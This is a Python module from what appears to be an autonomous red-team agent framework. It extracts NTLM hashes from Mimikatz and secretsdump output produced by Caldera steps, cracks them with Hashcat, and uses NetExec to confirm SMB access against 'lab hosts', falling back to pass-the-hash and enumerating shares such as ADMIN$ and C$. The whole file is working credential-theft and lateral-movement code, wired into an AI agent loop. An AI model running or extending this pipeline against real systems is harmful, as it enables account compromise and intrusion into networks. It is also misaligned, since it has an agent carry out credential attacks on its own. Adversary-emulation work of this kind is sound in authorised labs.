"""HexStrikeIntegration: parse Caldera step output for NTLM hashes,
crack with Hashcat, verify with NetExec, write results to SharedMemoryHub.

Runs crack+verify in a background thread so the agent loop is not blocked.
"""
import re
import threading
from concurrent.futures import ThreadPoolExecutor
from typing import Optional

from red.hexstrike.cracker import HashcatCracker, NetExecVerifier

# ── hash extraction patterns ──────────────────────────────────────────────────

# Mimikatz lsadump::sam / secretsdump: user:RID:LMhash:NThash:::
_MIMIKATZ_RE = re.compile(
    r'([\w.\-]+):\d+:[0-9a-fA-F]{32}:([0-9a-fA-F]{32}):::', re.MULTILINE
)
# Mimikatz sekurlsa::logonpasswords block: Username : <user> ... NTLM : <32-hex>
_SEKURLSA_USER_RE = re.compile(r'^\s*\*?\s*Username\s*:\s*([\w.\-$]+)', re.IGNORECASE)
_SEKURLSA_NTLM_RE = re.compile(r'^\s*\*?\s*NTLM\s*:\s*([0-9a-fA-F]{32})\b', re.IGNORECASE)

# LM-empty and NT-empty hashes — not useful to crack
_LM_EMPTY = 'aad3b435b51404eeaad3b435b51404ee'
_NT_EMPTY = '31d6cfe0d16ae931b73c59d7e0c089c0'


def extract_ntlm_hashes(text: str) -> list[dict]:
    """Return list of {user, nt_hash} dicts parsed from structured credential-dump output.

    Only structured formats (secretsdump/SAM `user:RID:LM:NT:::` and Mimikatz sekurlsa
    `Username : ...` + `NTLM : <32-hex>`) are extracted. Arbitrary standalone 32-char hex
    strings (GUIDs, MD5s, object IDs) are ignored to avoid false-positive Hashcat/SMB floods.
    """
    found = {}

    # 1. secretsdump / lsadump::sam format
    for m in _MIMIKATZ_RE.finditer(text or ''):
        user, nt = m.group(1), m.group(2).lower()
        if nt and nt not in ('0' * 32, _LM_EMPTY, _NT_EMPTY):
            found[nt] = found.get(nt) or {'user': user, 'nt_hash': nt}

    # 2. Mimikatz sekurlsa::logonpasswords format (Username followed by NTLM within same block)
    current_user = None
    for line in (text or '').splitlines():
        um = _SEKURLSA_USER_RE.match(line)
        if um:
            cand = um.group(1)
            current_user = None if cand.lower() in ('(null)', 'null') else cand
            continue
        nm = _SEKURLSA_NTLM_RE.match(line)
        if nm and current_user:
            nt = nm.group(1).lower()
            if nt not in found and nt not in ('0' * 32, _LM_EMPTY, _NT_EMPTY):
                found[nt] = {'user': current_user, 'nt_hash': nt}

    return list(found.values())


# ── integration class ─────────────────────────────────────────────────────────

class HexStrikeIntegration:
    """Call after each Caldera step to extract hashes and launch crack+verify.

    Usage in agent_loop:
        hexstrike = HexStrikeIntegration(hub=hub, lab_hosts=lab_hosts)
        hexstrike.process_step(step_output, path_id=0)

    Results appear in the hub as:
        {'kind': 'ntlm_hash',   'value': 'user:NThash'}
        {'kind': 'credential',  'value': 'user:plaintext_password'}
        {'kind': 'smb_access',  'value': 'host user:password  shares=[ADMIN$,C$]'}
    """

    def __init__(self, hub, lab_hosts: tuple, log=print, max_workers: int = 2):
        self._hub = hub
        self._lab_hosts = lab_hosts
        self._log = log
        self._seen_hashes: set[str] = set()   # avoid re-cracking same hash
        self._lock = threading.Lock()
        self._pool = ThreadPoolExecutor(max_workers=max(1, int(max_workers)), thread_name_prefix='hexstrike')

    def shutdown(self, wait: bool = False) -> None:
        self._pool.shutdown(wait=wait)

    def process_step(self, output: str, path_id: int = 0) -> None:
        """Parse output and submit bounded background crack+verify jobs for new hashes."""
        entries = extract_ntlm_hashes(output)
        new = []
        with self._lock:
            for e in entries:
                if e['nt_hash'] not in self._seen_hashes:
                    self._seen_hashes.add(e['nt_hash'])
                    new.append(e)

        for entry in new:
            if self._hub is not None:
                self._hub.write('ntlm_hash', f"{entry['user']}:{entry['nt_hash']}", path_id)
            self._log(f'[hexstrike] hash found: {entry["user"]}:{entry["nt_hash"][:8]}… → cracking')
            self._pool.submit(self._crack_and_verify, entry, path_id)

    def _crack_and_verify(self, entry: dict, path_id: int) -> None:
        user, nt_hash = entry['user'], entry['nt_hash']

        # 1. Try to crack the hash
        plaintext = HashcatCracker.crack_ntlm(nt_hash)
        if plaintext:
            self._log(f'[hexstrike] cracked {user}:{nt_hash[:8]}… → {plaintext!r}')
            if self._hub is not None:
                self._hub.write('credential', f'{user}:{plaintext}', path_id)
        else:
            self._log(f'[hexstrike] {nt_hash[:8]}… not in wordlist — trying pass-the-hash')

        # 2. Verify via NetExec SMB against each lab host
        for host in self._lab_hosts:
            if plaintext:
                ok = NetExecVerifier.verify_smb(host, user, password=plaintext)
                label = f'{user}:{plaintext}'
            else:
                ok = NetExecVerifier.verify_smb(host, user, nt_hash=nt_hash)
                label = f'{user}:hash:{nt_hash[:8]}…'

            if ok:
                self._log(f'[hexstrike] SMB access confirmed: {host}  {label}')
                shares = NetExecVerifier.enum_shares(
                    host, user,
                    password=plaintext if plaintext else None,
                    nt_hash=None if plaintext else nt_hash,
                )
                share_str = ','.join(shares) if shares else 'none'
                if self._hub is not None:
                    self._hub.write('smb_access',
                                    f'{host} {label}  shares=[{share_str}]', path_id)
            else:
                self._log(f'[hexstrike] SMB failed: {host}  {label}')
